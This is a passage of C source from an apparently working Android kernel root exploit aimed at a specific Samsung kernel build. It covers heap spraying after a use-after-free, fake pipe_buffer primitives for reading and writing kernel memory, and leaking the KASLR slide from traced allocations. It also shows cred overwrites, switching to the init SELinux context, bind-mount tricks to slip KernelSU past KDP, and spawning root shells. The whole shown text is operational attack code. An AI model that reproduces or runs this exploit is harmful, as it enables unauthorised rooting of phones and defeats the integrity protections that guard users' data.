                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                /*
                 * Order-0 reclaim the instant V's page is freed, before the
                 * system processes (kmxservice/knox) grab it.  Zero-mode
                 * only: a pipe page carries a parent=0 node, and in mode 2
                 * that would NULL task->cred instead of installing the fake
                 * cred.
                 */
                if (mode != 2 && mode != 6)
                    pipe_spray((unsigned)((V + 0x78) & 0xfff), target);
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (created[i])
            pthread_join(th[i], NULL);
    /*
     * Do NOT drain yet on the success path: the rb_erase write fires from
     * release_task() during waitpid(T) below, so the payload page at V+0x78
     * must stay allocated until then.
     */
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    dump_victim_trace(slab_pfn);
    if (!hit)
    {
        /*
         * The victim slab can stay in SLUB's partial list instead of
         * returning to the buddy allocator, so the spray never sees its
         * pfn.  Keep the zombie (the stale node is not erased while it is
         * unreaped) and let stage_write pick a new victim.
         */
        logf("[-] plant%d burst missed; holding zombie; retryable\n", tag);
        g_held++;
        /* No erase will use this payload (the zombie is held unreaped), so
         * reclaim the spray memory now. */
        drain_spray(use_alt_pool);
        res->retry = 1;
        return;
    }

    usleep(1000);
    int st = 0, reaped = 0;

    /*
     * The trigger child is normally SIGKILLed by its killer helper once the
     * exec thread dies, which runs the task cleanup (the rb_erase write).
     * On this kernel that helper sometimes never sees the exec thread die, so
     * a blocking waitpid hangs the whole exploit and the stuck process
     * eventually panics the device.  Wait with a timeout instead and SIGKILL
     * the child ourselves if needed: SIGKILL still runs do_exit and thus the
     * cleanup_timerqueue write, while never hanging.
     */
    for (int i = 0; i < 300 && !reaped; i++)
    {
        pid_t rp = waitpid(T, &st, WNOHANG);

        if (rp == T)
        {
            reaped = 1;
            break;
        }
        if (rp < 0)
            break;
        usleep(10000);
    }
    if (!reaped)
    {
        kill(T, SIGKILL);
        waitpid(T, &st, 0);
    }
    logf("[+] plant%d reaped status=%#x (reaped=%d)\n", tag, st, reaped);
    /* The erase already fired inside release_task() above, so the payload
     * page is no longer needed: reclaim the spray memory. */
    if (mode != 2 && mode != 6)
        drain_spray(0);
    res->A = V + 0x78;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : "verify");
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(1000000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            /*
             * Derive this boot's slide from the leaked cred call site
             * (prepare_creds' kmem_cache_alloc return address) and expect
             * dup_task_struct's kmem_cache_alloc_node site shifted by it.
             */
            if (c && site)
                tc = scan_task_allocs(raw, (size_t)n, getpid(), &task,
                                      site - CRED_SITE_STATIC +
                                          TASK_SITE_STATIC);
            else
                tc = scan_task_allocs(raw, (size_t)n, getpid(), &task, 0);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                if (c && site)
                {
                    g_slide = site - CRED_SITE_STATIC;
                    g_slide_set = 1;
                }
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/*
 * Re-exec'd by the shell-mode child after setuid(0).  Only now, with
 * euid 0, does the exec hand back the bounding-set capabilities, which
 * include CAP_SETGID.  Adding supplementary groups 1000 (system) and
 * 2000 (shell) lets the shell read /data, /data/app and
 * /data/local/tmp without changing euid, so the capabilities survive.
 */
static int setshell_main(const char *mode)
{
    gid_t groups[64];
    static const gid_t extra[] = {1000, 2000};
    int n = getgroups((int)(sizeof(groups) / sizeof(groups[0])), groups);
    int added = 0;
    {
        FILE *sf = fopen("/proc/self/status", "r");
        char line[256];

        if (sf)
        {
            while (fgets(line, sizeof(line), sf))
                if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
                    !strncmp(line, "CapInh:", 7) || !strncmp(line, "CapPrm:", 7) ||
                    !strncmp(line, "CapEff:", 7) || !strncmp(line, "CapBnd:", 7) ||
                    !strncmp(line, "NoNewPrivs:", 11))
                    logf("[setshell] %s", line);
            fclose(sf);
        }
        logf("[setshell] securebits=%ld\n",
             (long)prctl(PR_GET_SECUREBITS, 0, 0, 0, 0));
    }

    if (n < 0)
        n = 0;
    for (size_t i = 0; i < sizeof(extra) / sizeof(extra[0]); i++)
    {
        int have = 0;

        for (int j = 0; j < n; j++)
            if (groups[j] == extra[i])
                have = 1;
        if (!have && n < (int)(sizeof(groups) / sizeof(groups[0])))
        {
            groups[n++] = extra[i];
            added++;
        }
    }
    if (n && setgroups(n, groups) != 0)
        logf("[!] setgroups failed errno=%d\n", errno);
    else
        logf("[+] supplementary groups: +%d (1000/2000)\n", added);

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/*
 * Real-cred KSU stage.  Re-exec'd by the root child after setuid(0), so the
 * exec grants the bounding-set capabilities (SELinux is already permissive).
 * Unlike the fake-cred path this leaves task->cred pointing at a KDP-tracked
 * cred object, so security_integrity_current() does not panic.
 */
static int setksu_main(void)
{
    int cfd = open("/proc/self/attr/current", O_WRONLY);

    if (cfd >= 0)
    {
        (void)!write(cfd, "u:r:init:s0", 11);
        close(cfd);
    }
    if (unshare(CLONE_NEWNS) == 0)
    {
        (void)mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
        (void)mount("/data/local/tmp/w/ksud", "/system/bin/logcat",
                    NULL, MS_BIND, NULL);
    }
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        char *const av[] = {(char *)"sh",
                            (char *)"/data/local/tmp/ksu_stage.sh", NULL};

        execve("/system/bin/sh", av, envp);
    }
    _exit(127);
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    /* Unbuffered: if the child dies to a kernel fault its logs survive. */
    setvbuf(stdout, NULL, _IONBF, 0);
    pin(g_cpu);
    logf("[child] alive, waiting for go\n");
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    close(3);
    logf("[child] go received, calling getuid\n");

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            /*
             * While the exploit still holds SELinux permissive, move this
             * worker to the init domain: KSU's sepolicy only allows init
             * to reach the ksud domain (DirtyFrag bootstrap flow).
             */
            {
                int cfd = open("/proc/self/attr/current", O_WRONLY);

                if (cfd >= 0)
                {
                    (void)!write(cfd, "u:r:init:s0", 11);
                    close(cfd);
                }
            }
            /*
             * Android 16+ KDP SIGKILLs a directly exec'ed kdp-variant ksud
             * (exit 137).  Hide it behind a bind mount over
             * /system/bin/logcat inside a private mount namespace and exec
             * that path instead (fusion-s24u verified flow on S24U).
             */
            logf("[fake] pre-unshare ctx=%s\n",
                 mode && 0 ? "" : "");
            {
                char ctxbuf[128];
                int cfd = open("/proc/self/attr/current", O_RDONLY);

                if (cfd >= 0)
                {
                    int cn = read(cfd, ctxbuf, sizeof(ctxbuf) - 1);

                    if (cn > 0)
                    {
                        ctxbuf[cn] = 0;
                        logf("[fake] worker ctx=%s", ctxbuf);
                    }
                    close(cfd);
                }
            }
            if (unshare(CLONE_NEWNS) == 0)
            {
                (void)mount(NULL, "/", NULL, MS_REC | MS_PRIVATE, NULL);
                logf("[fake] bind rc=%d errno=%d\n",
                     (int)mount("/data/local/tmp/w/ksud", "/system/bin/logcat",
                                NULL, MS_BIND, NULL),
                     errno);
            }
            else
                logf("[fake] unshare failed errno=%d\n", errno);
            logf("[fake] exec'ing sh ksu_stage.sh\n");
            {
                char *const av[] = {(char *)"sh",
                                    (char *)"/data/local/tmp/ksu_stage.sh",
                                    NULL};

                execve("/system/bin/sh", av, envp);
            }
            logf("[fake] exec FAILED errno=%d\n", errno);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    if (!strcmp(mode, "ksu"))
    {
        char *const av[] = {(char *)"timer", (char *)"setksu", NULL};

        execve("/proc/self/exe", av, NULL);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            /*
             * Re-exec ourselves: the euid=0 exec grants the bset caps
             * (CAP_SETGID) needed to add the /data and /data/local/tmp
             * supplementary groups before handing over to the real sh.
             */
            char *const av[] = {(char *)"timer", (char *)"setshell",
                                (char *)"shell", NULL};

            execve("/proc/self/exe", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/*
 * Read kernel memory through the pipe fake-buffer primitive.  The address
 * must be a linear-map (direct-map) address.  Each call performs one timer
 * plant to repoint pipe->bufs at a fresh fake pipe_buffer; the pipe itself
 * is reused, so the caller only has to leak g_pipe_addr once.
 */
static int pipe_read_linear(int fd, unsigned long long addr, void *buf,
                            size_t len, unsigned char *raw)
{
    unsigned long long phys, pfn;
    struct plant_res r;
    size_t got = 0;

    if (!len || len >= 0x1000 ||
        addr < LINEAR_MAP_BASE || addr >= 0xffffffc000000000ULL)
        return -1;
    phys = addr - LINEAR_MAP_BASE;
    pfn = phys >> 12;
    g_pipe_target_page = VMEMMAP_BASE +
        (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
    g_pipe_target_off = (unsigned int)(phys & 0xfffULL);
    g_pipe_write = 0;
    memset(&r, 0, sizeof(r));
    for (int a = 0; a < 3 && !r.ok; a++)
    {
        logf("[+] kread addr=%#llx spage=%#llx off=%#x try=%d\n", addr,
             g_pipe_target_page, g_pipe_target_off, a + 1);
        run_plant(g_pipe_addr + PIPE_INFO_BUF_OFF, 1, 6, &r, raw, 0);
    }
    if (!r.ok)
        return -1;
    if (g_pipe_target_off + len > 0x1000)
        len = 0x1000 - g_pipe_target_off;
    while (got < len)
    {
        ssize_t n = read(fd, (unsigned char *)buf + got, len - got);

        if (n < 0)
        {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            break;
        got += (size_t)n;
    }
    return (int)got;
}

static void user_buf_set(unsigned char *page, unsigned long long spage,
                         unsigned int off, unsigned int len,
                         unsigned int flags)
{
    unsigned char *b = page + PIPE_BUF_FAKE_OFF;

    *(unsigned long long *)(b + 0x00) = spage;
    *(unsigned int *)(b + 0x08) = off;
    *(unsigned int *)(b + 0x0c) = len;
    *(unsigned long long *)(b + 0x10) =
        ANON_PIPE_BUF_OPS_STATIC + g_slide;
    *(unsigned int *)(b + 0x18) = flags;
}

static int user_pipe_read(int fd, unsigned char *page,
                          unsigned long long addr, void *buf, size_t len)
{
    unsigned long long phys = addr - LINEAR_MAP_BASE;
    unsigned long long pfn = phys >> 12;
    unsigned long long spage = VMEMMAP_BASE +
        (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
    unsigned int off = (unsigned int)(phys & 0xfffULL);
    size_t got = 0;
    int available = -1;

    if (!len || len >= 0x1000 ||
        addr < LINEAR_MAP_BASE || addr >= 0xffffffc000000000ULL)
        return -1;
    if (off + len > 0x1000)
        len = 0x1000 - off;
    /* FIONREAD reads pipe_buffer.len without dereferencing its ops pointer.
     * Prove that the kernel observes two successive changes to our user page
     * before letting pipe_read dereference ops on that page. */
    user_buf_set(page, spage, off, 0x53a, 0);
    if (ioctl(fd, FIONREAD, &available) != 0 || available != 0x53a)
    {
        logf("[-] user pipe backing probe 1: available=%d errno=%d\n",
             available, errno);
        return -1;
    }
    user_buf_set(page, spage, off, 0x79b, 0);
    if (ioctl(fd, FIONREAD, &available) != 0 || available != 0x79b)
    {
        logf("[-] user pipe backing probe 2: available=%d errno=%d\n",
             available, errno);
        return -1;
    }
    user_buf_set(page, spage, off, 0x1000, 0);
    while (got < len)
    {
        ssize_t n = read(fd, (unsigned char *)buf + got, len - got);

        if (n < 0)
        {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            break;
        got += (size_t)n;
    }
    return (int)got;
}

static int user_pipe_read_full(int fd, unsigned char *page,
                               unsigned long long addr, void *buf,
                               size_t len)
{
    size_t done = 0;

    while (done < len)
    {
        int n = user_pipe_read(fd, page, addr + done,
                               (unsigned char *)buf + done, len - done);

        if (n <= 0)
            return -1;
        done += (size_t)n;
    }
    return (int)done;
}

static int verify_kernel_phys_load(int fd, unsigned char *page)
{
    static const char banner_prefix[] =
        "Linux version 6.12.69-android16-6-p342046c-"
        "abogkiS948QOPS1BZK6-4k";
    if (!g_slide_set)
        return -1;
    /* Physical Image placement varies independently of the text slide on
     * BZK6. Search every 64 KiB-aligned start that keeps the complete Image
     * inside the observed RAM region. A match requires live kimage data or
     * the exact Image header plus the exact banner. */
    const int scan_count = (int)((KERNEL_PHYS_REGION_END -
        KERNEL_PHYS_REGION_BASE - KERNEL_IMAGE_SIZE) / KERNEL_PHYS_STEP) + 1;
    for (int pass = 0; pass <= scan_count; pass++)
    {
        unsigned char hdr[64];
        char banner[sizeof(banner_prefix)];
        unsigned long long candidate = pass == 0
            ? KERNEL_PHYS_START_GUESS + g_slide
            : KERNEL_PHYS_REGION_BASE +
              (unsigned long long)(pass - 1) * KERNEL_PHYS_STEP;
        unsigned long long alias = LINEAR_MAP_BASE + candidate;
        unsigned long long image_size;
        unsigned long long image_runtime[2] = {0, 0};
        unsigned long long wq = 0;
        unsigned char selinux_prefix[2] = {0xff, 0xff};
        unsigned long long expected_vaddr = KERNEL_VA_BASE + g_slide;

        if (pass && candidate == KERNEL_PHYS_START_GUESS + g_slide)
            continue;
        if (candidate < KERNEL_PHYS_REGION_BASE ||
            candidate + KERNEL_IMAGE_SIZE > KERNEL_PHYS_REGION_END)
            continue;
        if (pass && ((pass - 1) % 64) == 0)
            logf("[+] Image scan candidate %d/%d at %#llx\n",
                 pass, scan_count, candidate);
        if (user_pipe_read_full(
                fd, page,
                alias + (KIMAGE_VADDR_STATIC - KERNEL_VA_BASE),
                image_runtime, sizeof(image_runtime)) ==
                (int)sizeof(image_runtime) &&
            user_pipe_read_full(
                fd, page,
                alias + (SYSTEM_UNBOUND_WQ_STATIC - KERNEL_VA_BASE),
                &wq, sizeof(wq)) == (int)sizeof(wq) &&
            user_pipe_read_full(
                fd, page,
                alias + (SELINUX_STATE_STATIC - KERNEL_VA_BASE),
                selinux_prefix, sizeof(selinux_prefix)) ==
                (int)sizeof(selinux_prefix) &&
            image_runtime[0] == expected_vaddr &&
            image_runtime[0] - image_runtime[1] == candidate &&
            wq >= PAGE_OFFSET && wq < 0xffffffc000000000ULL &&
            !(wq & 0x3fULL) &&
            selinux_prefix[0] <= 1 && selinux_prefix[1] == 1)
        {
            g_phys_load = candidate;
            g_phys_load_set = 1;
            logf("[+] live kernel Image verified from kimage data "
                 "load=%#llx voffset=%#llx wq=%#llx\n",
                 g_phys_load, image_runtime[1], wq);
            return 0;
        }
        if (pass < 3 || (pass % 64) == 0)
            logf("[-] Image data candidate %#llx mismatch "
                 "vaddr=%#llx voffset=%#llx wq=%#llx selinux=%u/%u\n",
                 candidate, image_runtime[0], image_runtime[1], wq,
                 selinux_prefix[0], selinux_prefix[1]);
        if (user_pipe_read_full(fd, page, alias, hdr, sizeof(hdr)) !=
            (int)sizeof(hdr))
        {
            if (pass < 3 || (pass % 64) == 0)
                logf("[-] Image candidate %#llx header read failed\n",
                     candidate);
            continue;
        }
        image_size = u64(hdr, 16);
        if (u32(hdr, 0) != 0xfa405a4dU ||
            u32(hdr, 4) != 0x1488b819U ||
            u64(hdr, 8) != 0 ||
            image_size != KERNEL_IMAGE_SIZE ||
            u64(hdr, 24) != 0x0aULL ||
            u32(hdr, 56) != 0x644d5241U ||
            candidate + image_size > KERNEL_PHYS_REGION_END)
        {
            if (pass < 3 || (pass % 64) == 0)
                logf("[-] Image candidate %#llx header mismatch "
                     "code=%#x/%#x size=%#llx flags=%#llx magic=%#x\n",
                     candidate, u32(hdr, 0), u32(hdr, 4),
                     image_size, u64(hdr, 24), u32(hdr, 56));
            continue;
        }
        memset(banner, 0, sizeof(banner));
        if (user_pipe_read_full(
                fd, page,
                alias + (LINUX_BANNER_STATIC - KERNEL_VA_BASE),
                banner, sizeof(banner) - 1) !=
                (int)(sizeof(banner) - 1) ||
            memcmp(banner, banner_prefix, sizeof(banner_prefix) - 1))
        {
            logf("[-] Image candidate %#llx banner mismatch\n",
                 candidate);
            continue;
        }
        g_phys_load = candidate;
        g_phys_load_set = 1;
        logf("[+] kernel physical Image verified load=%#llx size=%#llx\n",
             g_phys_load, image_size);
        return 0;
    }
    logf("[-] no verified physical Image in %#llx-%#llx scan\n",
         KERNEL_PHYS_REGION_BASE,
         KERNEL_PHYS_REGION_END - KERNEL_IMAGE_SIZE);
    return -1;
}

static unsigned long long image_static_alias(unsigned long long static_addr)
{
    if (!g_phys_load_set || static_addr < KERNEL_VA_BASE)
        return 0;
    return LINEAR_MAP_BASE + g_phys_load +
           (static_addr - KERNEL_VA_BASE);
}

static int proof_contains(const unsigned char *buf, size_t len,
                          const char *needle)
{
    size_t needle_len = strlen(needle);

    if (!needle_len || needle_len > len)
        return 0;
    for (size_t i = 0; i + needle_len <= len; i++)
        if (!memcmp(buf + i, needle, needle_len))
            return 1;
    return 0;
}

static int validate_root_proof(void)
{
    struct stat st;
    unsigned char buf[1024];
    size_t used = 0;
    FILE *f;

    if (lstat(ROOT_PROOF_PATH, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_uid != 0 || st.st_nlink != 1)
        return 0;
    f = fopen(ROOT_PROOF_PATH, "r");
    if (!f)
        return 0;
    while (used + 1 < sizeof(buf))
    {
        size_t n = fread(buf + used, 1, sizeof(buf) - 1 - used, f);

        used += n;
        if (!n)
            break;
    }
    fclose(f);
    /*
     * /proc/self/attr/current includes a trailing NUL.  Treat the proof as
     * bytes so a marker written after that context value remains visible.
     */
    if (!proof_contains(buf, used, "uid=0(") ||
        !proof_contains(buf, used, "ROOT_SHELL_OK") ||
        !proof_contains(buf, used, "u:r:"))
        return 0;
    if (g_umh_ksu && !proof_contains(buf, used, "KERNELSU_LIVE"))
        return 0;
    return 1;
}

static int ksu_install_failed(void)
{
    struct stat st;
    unsigned char buf[1024];
    size_t used;
    FILE *f;

    if (lstat(ROOT_PROOF_PATH, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_uid != 0 || st.st_nlink != 1)
        return 0;
    f = fopen(ROOT_PROOF_PATH, "r");
    if (!f)
        return 0;
    used = fread(buf, 1, sizeof(buf), f);
    fclose(f);
    return proof_contains(buf, used, "KSU_LATELOAD_RC=") &&
           !proof_contains(buf, used, "KSU_LATELOAD_RC=0\n");
}

static int user_pipe_write(int fd, unsigned char *page,
                           unsigned long long addr, const void *buf,
                           size_t len)
{
    unsigned long long phys;
    unsigned long long pfn;
    unsigned long long spage;
    unsigned int off;
    ssize_t n;
    int e;
    int available = -1;

    if (addr >= KERNEL_VA_BASE + g_slide &&
        addr < KERNEL_VA_BASE + g_slide + 0x4000000ULL)
    {
        if (!g_phys_load_set)
            return -1;
        phys = g_phys_load + (addr - (KERNEL_VA_BASE + g_slide));
        addr = LINEAR_MAP_BASE + phys;
    }
    if (addr < LINEAR_MAP_BASE || addr >= 0xffffffc000000000ULL)
        return -1;
    phys = addr - LINEAR_MAP_BASE;
    pfn = phys >> 12;
    spage = VMEMMAP_BASE +
        (pfn - (MEMSTART_ADDR >> 12)) * STRUCT_PAGE_SIZE;
    off = (unsigned int)(phys & 0xfffULL);
    if (off + len > 0x1000)
        len = 0x1000 - off;
    user_buf_set(page, spage, off, 0x53a, 0x10);
    if (ioctl(fd, FIONREAD, &available) != 0 || available != 0x53a)
    {
        logf("[-] user pipe write backing probe 1: available=%d errno=%d\n",
             available, errno);
        return -1;
    }
    user_buf_set(page, spage, off, 0x79b, 0x10);
    if (ioctl(fd, FIONREAD, &available) != 0 || available != 0x79b)
    {
        logf("[-] user pipe write backing probe 2: available=%d errno=%d\n",
             available, errno);
        return -1;
    }
    user_buf_set(page, spage, off, 0, 0x10); /* CAN_MERGE */
    errno = 0;
    n = write(fd, buf, len);
    e = errno;
    logf("[+] user_pipe_write addr=%#llx off=%#x n=%zd errno=%d\n",
         addr, off, n, e);
    return (int)n;
}

static int marker_pin_check(void)
{
    unsigned char *page = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    struct iovec iov = {.iov_base = page, .iov_len = 1};
    int pin_pipe[2] = {-1, -1};
    int available = -1;
    unsigned char readback = 0;
    int ok = 0;

    if (page == MAP_FAILED || pipe(pin_pipe) != 0)
        goto out;
    page[0] = 'A';
    if (vmsplice(pin_pipe[1], &iov, 1, 0) != 1 ||
        ioctl(pin_pipe[0], FIONREAD, &available) != 0 || available != 1)
        goto out;
    page[0] = 'B';
    if (read(pin_pipe[0], &readback, 1) != 1 || readback != 'B')
        goto out;
    ok = 1;
out:
    logf("[%c] marker pin check: vmsplice/FIONREAD/mutable page %s "
         "errno=%d\n", ok ? '+' : '-', ok ? "passed" : "failed", errno);
    if (pin_pipe[0] >= 0)
        close(pin_pipe[0]);
    if (pin_pipe[1] >= 0)
        close(pin_pipe[1]);
    if (page != MAP_FAILED)
        munmap(page, 0x1000);
    return ok ? 0 : 1;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0, ksu_mode = 0;
    int calibrate_only = 0;
    int pipeleak_mode = 0, piperead_mode = 0, ipctest_mode = 0;
    int readwq_mode = 0, readaddr_mode = 0, pipewrite_mode = 0;
    int umhpipe_mode = 0;
    int umhproof_mode = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    if (argc > 1 && !strcmp(argv[1], "ksucontrol"))
    {
        logf("KSU_CONTROL_PROBE_V1\n");
        return verify_ksu_control() == 0 ? 0 : 1;
    }
    if (argc > 1 && !strcmp(argv[1], "cgroupcheck"))
    {
        char path[128];
        struct stat st;
        if (read_unified_cgroup(path, sizeof(path)) ||
            stat("/sys/fs/cgroup/system/uid_0/cgroup.procs", &st))
            return 1;
        logf("HOLDER_CGROUP_LAYOUT source=%s target_uid=%ld "
             "target_gid=%ld mode=%#o\n", path, (long)st.st_uid,
             (long)st.st_gid, st.st_mode & 07777);
        return 0;
    }
    if (argc > 1 && !strcmp(argv[1], "cgroupmovecheck"))
    {
        /* Benign short-lived probe: no timer is created and no UAF is fired. */
        g_held = 1;
        return detach_held_zombies_from_adbd() == 0 ? 0 : 1;
    }
    if (argc > 1 && !strcmp(argv[1], "pincheck"))
        return marker_pin_check();
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");
    if (argc > 1 && !strcmp(argv[1], "setshell"))
        return setshell_main(argc > 2 ? argv[2] : "shell");
    if (argc > 1 && !strcmp(argv[1], "setksu"))
        return setksu_main();

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "ksu"))
        ksu_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "calibrate"))
        calibrate_only = 1;
    if (argc > 1 && !strcmp(argv[1], "pipeleak"))
        pipeleak_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "piperead"))
        piperead_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "readwq"))
        readwq_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "pipewrite"))
        pipewrite_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "umhpipe"))
        umhpipe_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "umhpipe-ksu"))
    {
        umhpipe_mode = 1;
        g_umh_ksu = 1;
    }
    if (argc > 1 && !strcmp(argv[1], "umhread"))
    {
        umhpipe_mode = 1;
        g_umh_dry = 1;
    }
